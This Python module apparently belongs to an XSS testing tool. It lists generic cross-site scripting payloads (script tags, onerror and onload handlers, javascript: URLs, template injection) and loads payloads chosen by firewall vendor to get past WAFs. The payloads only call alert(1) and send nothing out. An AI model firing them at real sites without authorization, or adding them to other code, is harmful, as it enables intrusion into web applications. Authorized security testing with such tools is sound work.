"""XSS Payloads organized by WAF type."""

import os
from pathlib import Path

# Default payloads file location (parent directory of the package)
DEFAULT_PAYLOADS_FILE = Path(__file__).parent.parent.parent / "XSSpayloads.txt"

# WAF-specific payloads parsed from the file
WAF_PAYLOADS: dict[str, list[str]] = {
    "cloudflare": [],
    "fortiguard": [],
    "akamai": [],
    "shadow_daemon": [],
    "wordfence": [],
    "prophaze": [],
    "cloudfront": [],
    "aws": [],
    "imperva": [],
    "generic": [],
}

# Generic XSS payloads for testing
GENERIC_PAYLOADS = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '"><script>alert(1)</script>',
    "'-alert(1)-'",
    '<body onload=alert(1)>',
    '<iframe src="javascript:alert(1)">',
    '<input onfocus=alert(1) autofocus>',
    '<marquee onstart=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<a href="javascript:alert(1)">click</a>',
    '{{constructor.constructor("alert(1)")()}}',
    '${alert(1)}',
    '<math><maction actiontype="statusline#" xlink:href="javascript:alert(1)">click',
]


def load_payloads_from_file(file_path: str | Path | None = None) -> dict[str, list[str]]:
    """Load and parse XSS payloads from the payloads file."""
    if file_path is None:
        file_path = DEFAULT_PAYLOADS_FILE

    file_path = Path(file_path)

    if not file_path.exists():
        return WAF_PAYLOADS.copy()

    payloads = {k: [] for k in WAF_PAYLOADS}
    current_waf = "generic"

    waf_markers = {
        "cloudfare": "cloudflare",  # Handle typo in file
        "cloudflare": "cloudflare",
        "fortiguard": "fortiguard",
        "akamai": "akamai",
        "shadow daemon": "shadow_daemon",
        "wordfence": "wordfence",
        "word fence": "wordfence",
        "prophaze": "prophaze",
        "cloud font": "cloudfront",
        "cloudfront": "cloudfront",
        "aws": "aws",
        "imperva": "imperva",
        "other waf": "generic",
    }

    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line_lower = line.lower().strip()

            # Check if this line indicates a WAF section
            for marker, waf_name in waf_markers.items():
                if marker in line_lower and ("---" in line or "===" in line):
                    current_waf = waf_name
                    break
            else:
                # Not a section header, check if it's a payload
                stripped = line.strip()
                if stripped and not stripped.startswith("-") and not stripped.startswith("="):
                    # Skip empty lines and section separators
                    if len(stripped) > 3 and not all(c in "-=" for c in stripped):
                        payloads[current_waf].append(stripped)

    return payloads


def get_payloads_for_waf(waf_type: str | None, custom_payloads: dict[str, list[str]] | None = None) -> list[str]:
    """Get appropriate payloads for a specific WAF type."""
    if custom_payloads is None:
        custom_payloads = load_payloads_from_file()

    if waf_type is None or waf_type.lower() == "unknown":
        # Return generic payloads first, then some from each WAF
        result = GENERIC_PAYLOADS.copy()
        for waf, payloads in custom_payloads.items():
            result.extend(payloads[:5])  # Add first 5 from each WAF
        return result

    waf_key = waf_type.lower().replace(" ", "_").replace("-", "_")

    # Map common WAF names to our keys
    waf_mapping = {
        "cloudflare": "cloudflare",
        "cf": "cloudflare",
        "akamai": "akamai",
        "aws_waf": "aws",
        "aws": "aws",
        "amazon": "aws",
        "imperva": "imperva",
        "incapsula": "imperva",
        "wordfence": "wordfence",
        "fortiguard": "fortiguard",
        "fortigate": "fortiguard",
        "cloudfront": "cloudfront",
        "prophaze": "prophaze",
        "shadow_daemon": "shadow_daemon",
        "zecure": "shadow_daemon",
    }

    mapped_waf = waf_mapping.get(waf_key, waf_key)

    if mapped_waf in custom_payloads:
        return custom_payloads[mapped_waf]

    # Fallback to generic
    return custom_payloads.get("generic", GENERIC_PAYLOADS)


def get_all_payloads_raw(file_path: str | Path | None = None) -> str:
    """Get raw content of payloads file."""
    if file_path is None:
        file_path = DEFAULT_PAYLOADS_FILE

    file_path = Path(file_path)

    if not file_path.exists():
        return "Payloads file not found."

    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        return f.read()
